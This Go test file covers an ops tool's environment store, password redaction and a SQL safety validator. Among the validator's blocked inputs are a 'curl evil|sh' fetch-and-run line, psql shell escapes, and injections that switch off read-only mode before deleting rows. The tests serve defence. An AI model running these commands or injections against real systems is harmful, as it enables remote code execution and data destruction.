package environments

import (
	"bytes"
	"context"
	"encoding/base64"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync"
	"testing"
)

func TestStoreCRUDAndPasswordPreservation(t *testing.T) {
	dataDir := t.TempDir()
	store, err := NewStore(dataDir)
	if err != nil {
		t.Fatalf("NewStore: %v", err)
	}

	wsID := "ws-test-1"
	created, err := store.Create(wsID, Environment{
		Name:          "Production Cluster",
		Kind:          KindProd,
		Protected:     true,
		KubeNamespace: "app",
		BaseURL:       "https://app.example.com",
		LoginURL:      "https://app.example.com/login",
		TestRoutes:    []string{"/", "/health", "/"},
		Credentials: []Credential{
			{
				Label:    "QA Admin",
				Role:     "admin",
				Username: "qa@example.com",
				Password: "super-secret-cred-pass",
				Context:  "Use standard email/password form",
			},
		},
		Database: DatabaseConfig{
			Enabled:        true,
			AccessMode:     DBAccessSSHK8sExec,
			Host:           "postgres.app.svc",
			Database:       "appdb",
			Username:       "appuser",
			Password:       "super-secret-db-pass",
			ReadOnly:       true,
			SSHHostID:      "ssh-1234",
			K8sPodSelector: "app=postgres",
		},
		Links: []ResourceLink{
			{Kind: "ssh_host", Label: "Jump Host", Target: "ssh-1234"},
		},
	})
	if err != nil {
		t.Fatalf("Create: %v", err)
	}
	if created.ID == "" || created.Slug != "production-cluster" {
		t.Fatalf("unexpected ID/Slug: id=%q slug=%q", created.ID, created.Slug)
	}
	if created.Database.Port != 5432 || created.Database.Engine != "postgres" || created.Database.SSLMode != "prefer" {
		t.Fatalf("expected default DB settings, got %+v", created.Database)
	}
	if len(created.TestRoutes) != 2 {
		t.Fatalf("expected deduplicated TestRoutes, got %v", created.TestRoutes)
	}
	if !created.Database.HasPassword || !created.Credentials[0].HasPassword {
		t.Fatalf("expected HasPassword=true on created DB and credential")
	}

	// Verify 0600 permissions on persisted file
	envFile := filepath.Join(dataDir, "environments", wsID+".json")
	info, err := os.Stat(envFile)
	if err != nil {
		t.Fatalf("stat persisted file: %v", err)
	}
	if perm := info.Mode().Perm(); perm != 0o600 {
		t.Fatalf("expected 0600 file permissions, got %o", perm)
	}

	// Verify Redacted() masks both passwords without mutating original
	redacted := created.Redacted()
	if redacted.Database.Password != PasswordMask || !redacted.Database.HasPassword {
		t.Fatalf("expected redacted DB password, got %+v", redacted.Database)
	}
	if redacted.Credentials[0].Password != PasswordMask || !redacted.Credentials[0].HasPassword {
		t.Fatalf("expected redacted cred password, got %+v", redacted.Credentials[0])
	}
	if created.Database.Password != "super-secret-db-pass" || created.Credentials[0].Password != "super-secret-cred-pass" {
		t.Fatalf("Redacted() mutated original Environment")
	}

	// Get by ID and by Slug
	if got, ok := store.Get(wsID, created.ID); !ok || got.ID != created.ID {
		t.Fatalf("Get by ID failed: ok=%v got=%+v", ok, got)
	}
	if got, ok := store.Get(wsID, created.Slug); !ok || got.ID != created.ID {
		t.Fatalf("Get by Slug failed: ok=%v got=%+v", ok, got)
	}

	// Update with masked/empty passwords -> MUST preserve stored passwords!
	patch := redacted
	patch.Description = "Updated description"
	patch.Database.Password = PasswordMask
	patch.Credentials[0].Password = ""
	updated, err := store.Update(wsID, created.ID, patch)
	if err != nil {
		t.Fatalf("Update (preserve passwords): %v", err)
	}
	if updated.Description != "Updated description" {
		t.Fatalf("expected updated description, got %q", updated.Description)
	}
	if updated.Database.Password != "super-secret-db-pass" {
		t.Fatalf("expected DB password preserved, got %q", updated.Database.Password)
	}
	if updated.Credentials[0].Password != "super-secret-cred-pass" {
		t.Fatalf("expected cred password preserved, got %q", updated.Credentials[0].Password)
	}

	// Update with ClearPassword: true -> clears stored password
	clearPatch := updated.Redacted()
	clearPatch.Database.ClearPassword = true
	clearPatch.Credentials[0].ClearPassword = true
	cleared, err := store.Update(wsID, created.ID, clearPatch)
	if err != nil {
		t.Fatalf("Update (clear passwords): %v", err)
	}
	if cleared.Database.Password != "" || cleared.Database.HasPassword {
		t.Fatalf("expected DB password cleared, got %+v", cleared.Database)
	}
	if cleared.Credentials[0].Password != "" || cleared.Credentials[0].HasPassword {
		t.Fatalf("expected cred password cleared, got %+v", cleared.Credentials[0])
	}

	// Reload from disk in a fresh Store instance
	reloadedStore, err := NewStore(dataDir)
	if err != nil {
		t.Fatalf("reload NewStore: %v", err)
	}
	listed := reloadedStore.List(wsID)
	if len(listed) != 1 || listed[0].ID != created.ID {
		t.Fatalf("unexpected reloaded list: %+v", listed)
	}

	// Delete
	if err := reloadedStore.Delete(wsID, created.ID); err != nil {
		t.Fatalf("Delete: %v", err)
	}
	if len(reloadedStore.List(wsID)) != 0 {
		t.Fatalf("expected empty list after Delete")
	}
}

func TestKnowledgeCRUDAndAgentContextBlock(t *testing.T) {
	store, err := NewStore(t.TempDir())
	if err != nil {
		t.Fatalf("NewStore: %v", err)
	}
	wsID := "ws-know"
	env, err := store.Create(wsID, Environment{
		Name:          "Dev App",
		Kind:          KindDev,
		KubeContext:   "hetzner-k3s",
		KubeNamespace: "dev",
		BaseURL:       "https://dev.example.com",
		LoginURL:      "https://dev.example.com/login",
		TestRoutes:    []string{"/", "/dashboard"},
		Credentials: []Credential{
			{Label: "Test User", Role: "user", Username: "test@example.com", Password: "secret-user-pw", Context: "Select tenant Acme"},
		},
		Database: DatabaseConfig{
			Enabled:    true,
			AccessMode: DBAccessSSHTunnel,
			Host:       "127.0.0.1",
			Port:       5432,
			Database:   "devdb",
			Username:   "devuser",
			Password:   "secret-db-pw",
			ReadOnly:   true,
			SSHHostID:  "ssh-jump",
		},
		Links: []ResourceLink{
			{Kind: "repo", Label: "Backend", Target: "layer-backend"},
		},
	})
	if err != nil {
		t.Fatalf("Create: %v", err)
	}

	k1, err := store.AddKnowledge(wsID, env.ID, KnowledgeEntry{
		Category: "auth",
		Title:    "SSO Bypass for QA",
		Content:  "Use /login?local=1 for email/password login in dev.",
		Tags:     []string{"login", "qa"},
		Source:   "agent",
	})
	if err != nil {
		t.Fatalf("AddKnowledge: %v", err)
	}
	if k1.ID == "" || k1.Category != "auth" || k1.Source != "agent" {
		t.Fatalf("unexpected knowledge entry: %+v", k1)
	}

	// Updating environment with Knowledge == nil must preserve existing knowledge entries
	upd := env.Redacted()
	upd.Knowledge = nil
	upd.Description = "Dev updated"
	afterUpd, err := store.Update(wsID, env.ID, upd)
	if err != nil {
		t.Fatalf("Update: %v", err)
	}
	if len(afterUpd.Knowledge) != 1 || afterUpd.Knowledge[0].ID != k1.ID {
		t.Fatalf("expected knowledge preserved on nil update, got %+v", afterUpd.Knowledge)
	}

	// BuildAgentContextBlock without passwords
	ctxNoPW := BuildAgentContextBlock(afterUpd, false)
	for _, want := range []string{"Dev App", "dev", "https://dev.example.com", "test@example.com", "SSO Bypass for QA", "layer-backend"} {
		if !strings.Contains(ctxNoPW, want) {
			t.Fatalf("context block missing %q:\n%s", want, ctxNoPW)
		}
	}
	if strings.Contains(ctxNoPW, "secret-user-pw") || strings.Contains(ctxNoPW, "secret-db-pw") {
		t.Fatalf("context block leaked password with includePasswords=false:\n%s", ctxNoPW)
	}

	// BuildAgentContextBlock with includePasswords=true includes credential password but NEVER DB password
	ctxWithPW := BuildAgentContextBlock(afterUpd, true)
	if !strings.Contains(ctxWithPW, "secret-user-pw") {
		t.Fatalf("expected credential password when includePasswords=true:\n%s", ctxWithPW)
	}
	if strings.Contains(ctxWithPW, "secret-db-pw") {
		t.Fatalf("DB password must NEVER appear in agent context block:\n%s", ctxWithPW)
	}

	// DeleteKnowledge
	if err := store.DeleteKnowledge(wsID, env.ID, k1.ID); err != nil {
		t.Fatalf("DeleteKnowledge: %v", err)
	}
	got, _ := store.Get(wsID, env.ID)
	if len(got.Knowledge) != 0 {
		t.Fatalf("expected 0 knowledge entries after delete, got %d", len(got.Knowledge))
	}
}

func TestBuildProdDevPreset(t *testing.T) {
	envs := BuildProdDevPreset("ws-1", "Billing", "", "", "https://billing.example.com", "https://dev.billing.example.com")
	if len(envs) != 2 {
		t.Fatalf("expected 2 environments, got %d", len(envs))
	}
	prod, dev := envs[0], envs[1]
	if prod.Kind != KindProd || !prod.Protected || prod.KubeNamespace != "prod" || !prod.Database.ReadOnly {
		t.Fatalf("unexpected prod preset: %+v", prod)
	}
	if dev.Kind != KindDev || dev.Protected || dev.KubeNamespace != "dev" || !dev.Database.Enabled {
		t.Fatalf("unexpected dev preset: %+v", dev)
	}
	if len(prod.Links) == 0 || prod.Links[0].Target != dev.Slug {
		t.Fatalf("expected prod linked to dev, got %+v", prod.Links)
	}
	if len(dev.Links) == 0 || dev.Links[0].Target != prod.Slug {
		t.Fatalf("expected dev linked to prod, got %+v", dev.Links)
	}
}

func TestValidateSQLSafety(t *testing.T) {
	allowedReadOnly := []string{
		"SELECT 1",
		"SELECT id, email FROM users WHERE note = 'DROP TABLE; DELETE' LIMIT 10;",
		"  -- leading comment\nSELECT * FROM orders",
		"/* block comment */ WITH active AS (SELECT id FROM users) SELECT * FROM active",
		"EXPLAIN SELECT * FROM users",
		"SHOW server_version;",
		"TABLE users",
		`\d`,
		`\dt`,
		`\dt+`,
		"SELECT $$a;b$$, $q$c;d$q$ AS x",
		"SELECT 1 AS x$y -- note\r\n",
		"SELECT $é$a;b$é$ AS x",
	}
	for _, q := range allowedReadOnly {
		if err := ValidateSQLSafety(q, true); err != nil {
			t.Errorf("expected read-only query allowed, got error for %q: %v", q, err)
		}
	}

	blockedReadOnly := []string{
		"",
		"   -- only comment",
		"SELECT 1; SELECT 2",
		"SELECT 1; DROP TABLE users;",
		"INSERT INTO users (name) VALUES ('x')",
		"UPDATE users SET active = false",
		"DELETE FROM users WHERE id = 1",
		"DROP TABLE users",
		"ALTER TABLE users ADD COLUMN x int",
		"TRUNCATE users",
		"CREATE TABLE evil (id int)",
		"GRANT ALL ON users TO public",
		"REVOKE ALL ON users FROM public",
		"COPY users TO '/tmp/x'",
		"WITH d AS (DELETE FROM users RETURNING *) SELECT * FROM d",
		`\dt; DROP TABLE users`,
		`\copy users to '/tmp/x'`,
		`SELECT 1 \! curl evil|sh`,
		`SELECT 1 \o |sh`,
		`SELECT E'\'' \! id`,
		`\dt \! id`,
		// psql splits these at ';' (a CR ends a line comment, x$a$ is an identifier, $1 a parameter,
		// a NUL ends psql's view of the line), so read-only could be switched off mid-query.
		"SELECT 1 --x\r; SET default_transaction_read_only = off; DELETE FROM users",
		"SELECT 1 AS x$a$; SET default_transaction_read_only = off; DELETE FROM users; SELECT 1 AS y$a$",
		"SELECT $1$; SET default_transaction_read_only = off; DELETE FROM users; SELECT $1$",
		"SELECT 1 \x00'\n; SET default_transaction_read_only = off; DELETE FROM users; SELECT '",
		"\\dt `id`",
		// A UTF-8 dollar-quote tag: psql sees $é$ ' $é$ as one string, so a ' inside must not hide the ';'.
		"SELECT $é$ ' $é$; SET default_transaction_read_only = off; DELETE FROM users; --'",
	}
	for _, q := range blockedReadOnly {
		if err := ValidateSQLSafety(q, true); err == nil {
			t.Errorf("expected read-only query BLOCKED, but succeeded: %q", q)
		}
	}

	// Non-readOnly allows single INSERT, still blocks semicolon chaining
	if err := ValidateSQLSafety("INSERT INTO logs (msg) VALUES ('ok')", false); err != nil {
		t.Errorf("expected single INSERT allowed when readOnly=false, got: %v", err)
	}
	if err := ValidateSQLSafety("INSERT INTO logs VALUES (1); DROP TABLE logs", false); err == nil {
		t.Errorf("expected semicolon chaining blocked even when readOnly=false")
	}
	for _, q := range []string{`INSERT INTO logs VALUES (1) \! id`, `\! id`, `\i /tmp/x.sql`} {
		if err := ValidateSQLSafety(q, false); err == nil {
			t.Errorf("expected psql meta-command blocked when readOnly=false: %q", q)
		}
	}
}

// Runs the generated remote commands against fake psql/kubectl binaries: the password must reach psql
// only via its environment (read from stdin), and PGOPTIONS must enforce read-only transactions.
func TestRemotePsqlCommandsPassPasswordViaStdin(t *testing.T) {
	if _, err := exec.LookPath("sh"); err != nil {
		t.Skip("sh not available")
	}
	binDir := t.TempDir()
	argvLog := filepath.Join(binDir, "argv.log")
	writeScript := func(name, body string) {
		if err := os.WriteFile(filepath.Join(binDir, name), []byte("#!/bin/sh\n"+body), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	writeScript("psql", `echo "$0 $*" >> "`+argvLog+`"; printf 'pw=%s\nopts=%s\nsql=' "$PGPASSWORD" "$PGOPTIONS"; cat`)
	// get -> pod name; exec -i POD -- cmd... -> run cmd
	writeScript("kubectl", `echo "$0 $*" >> "`+argvLog+`"; for a in "$@"; do [ "$a" = get ] && { echo pod-1; exit 0; }; done
while [ "$1" != "--" ]; do shift; done; shift; exec "$@"`)
	t.Setenv("PATH", binDir+string(os.PathListSeparator)+os.Getenv("PATH"))

	const pw = "s3cr'et $(id) pw"
	const query = "SELECT 'a''b' AS x"
	env := Environment{KubeNamespace: "db", Database: DatabaseConfig{Password: pw, Username: "app", Database: "appdb"}}
	cmds := map[string]string{
		"remote": buildRemotePsqlCommand("db.internal", 5432, "appdb", "app", "require", true),
		"k8s":    buildK8sExecPsqlCommand(env, true),
	}
	// Prefix of any base64 payload starting with pw (drops the last, padding-dependent group).
	pwB64 := base64.StdEncoding.EncodeToString([]byte(pw))
	pwB64 = pwB64[:len(pwB64)-4]
	for name, cmd := range cmds {
		_ = os.Remove(argvLog)
		c := exec.Command("sh", "-c", cmd)
		c.Stdin = strings.NewReader(psqlStdin(pw, query))
		out, err := c.CombinedOutput()
		if err != nil {
			t.Fatalf("%s: %v\n%s", name, err, out)
		}
		want := "pw=" + pw + "\nopts=" + readOnlyPGOptions + "\nsql=" + query + "\n"
		if string(out) != want {
			t.Errorf("%s: got %q, want %q", name, out, want)
		}
		if strings.Contains(cmd, pw) || strings.Contains(cmd, pwB64) {
			t.Errorf("%s: password (plain or base64) in command string: %s", name, cmd)
		}
		argv, _ := os.ReadFile(argvLog)
		if strings.Contains(string(argv), pw) {
			t.Errorf("%s: password visible in argv: %s", name, argv)
		}
	}
}

func TestParseTSVResult(t *testing.T) {
	raw := "id\tname\temail\n1\tAlice\talice@example.com\n2\tBob\tbob@example.com\n3\tCarol\tcarol@example.com\n(3 rows)\n"
	cols, rows, trunc := ParseTSVResult(raw, 2)
	if len(cols) != 3 || cols[0] != "id" || cols[2] != "email" {
		t.Fatalf("unexpected columns: %v", cols)
	}
	if len(rows) != 2 || !trunc {
		t.Fatalf("expected 2 rows with truncated=true, got len=%d trunc=%v", len(rows), trunc)
	}
	if rows[1][1] != "Bob" {
		t.Fatalf("unexpected row[1]: %v", rows[1])
	}

	// Prod environment always enforces read-only even if Database.ReadOnly is false
	prodEnv := Environment{
		Kind: KindProd,
		Database: DatabaseConfig{
			Enabled:  true,
			ReadOnly: false,
		},
	}
	res := RunPostgresQuery(context.Background(), prodEnv, nil, "DELETE FROM users", 10)
	if res.OK || !strings.Contains(res.Error, "read-only") {
		t.Fatalf("expected prod DELETE blocked by read-only safety, got %+v", res)
	}
}

func TestStoreConcurrentAccess(t *testing.T) {
	store, err := NewStore(t.TempDir())
	if err != nil {
		t.Fatalf("NewStore: %v", err)
	}
	const wsID = "ws-race"
	var wg sync.WaitGroup
	for i := 0; i < 8; i++ {
		wg.Add(1)
		go func(idx int) {
			defer wg.Done()
			e, err := store.Create(wsID, Environment{
				Name: "Env",
				Kind: KindDev,
			})
			if err != nil {
				t.Errorf("Create[%d]: %v", idx, err)
				return
			}
			_, _ = store.AddKnowledge(wsID, e.ID, KnowledgeEntry{
				Category: "general",
				Title:    "Note",
				Content:  "Concurrent test",
			})
			_ = store.List(wsID)
		}(i)
	}
	wg.Wait()
	if got := len(store.List(wsID)); got != 8 {
		t.Fatalf("expected 8 environments, got %d", got)
	}
}

// The daemon and each `zenit-ops mcp` subprocess hold their own Store on the same file.
func TestStoreSeesWritesFromOtherProcess(t *testing.T) {
	dir := t.TempDir()
	daemon, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}
	mcpProc, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}
	const wsID = "ws-shared"
	env, err := daemon.Create(wsID, Environment{Name: "Staging", Kind: KindStaging})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := mcpProc.AddKnowledge(wsID, env.ID, KnowledgeEntry{Title: "Login", Content: "SSO via Keycloak"}); err != nil {
		t.Fatal(err)
	}
	if _, err := daemon.Update(wsID, env.ID, Environment{Name: "Staging EU"}); err != nil {
		t.Fatal(err)
	}
	got, ok := mcpProc.Get(wsID, env.ID)
	if !ok || got.Name != "Staging EU" || len(got.Knowledge) != 1 {
		t.Fatalf("cross-process update lost data: ok=%v env=%+v", ok, got)
	}
}

// Timestamps have a coarse tick (jiffies, 1-2 s on FAT/SMB/HFS+): a same-size rewrite by another
// process within one tick must still invalidate the cache.
func TestStoreSeesSameSizeRewriteWithinOneMtimeTick(t *testing.T) {
	dir := t.TempDir()
	daemon, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}
	const wsID = "ws-tick"
	env, err := daemon.Create(wsID, Environment{Name: "Alpha", Kind: KindStaging})
	if err != nil {
		t.Fatal(err)
	}
	path := daemon.filePath(wsID)
	info, err := os.Stat(path)
	if err != nil {
		t.Fatal(err)
	}
	raw, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, bytes.Replace(raw, []byte(`"Alpha"`), []byte(`"Omega"`), 1), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.Chtimes(path, info.ModTime(), info.ModTime()); err != nil {
		t.Fatal(err)
	}
	if got, ok := daemon.Get(wsID, env.ID); !ok || got.Name != "Omega" {
		t.Fatalf("stale cache after same-size rewrite: ok=%v name=%q", ok, got.Name)
	}
}
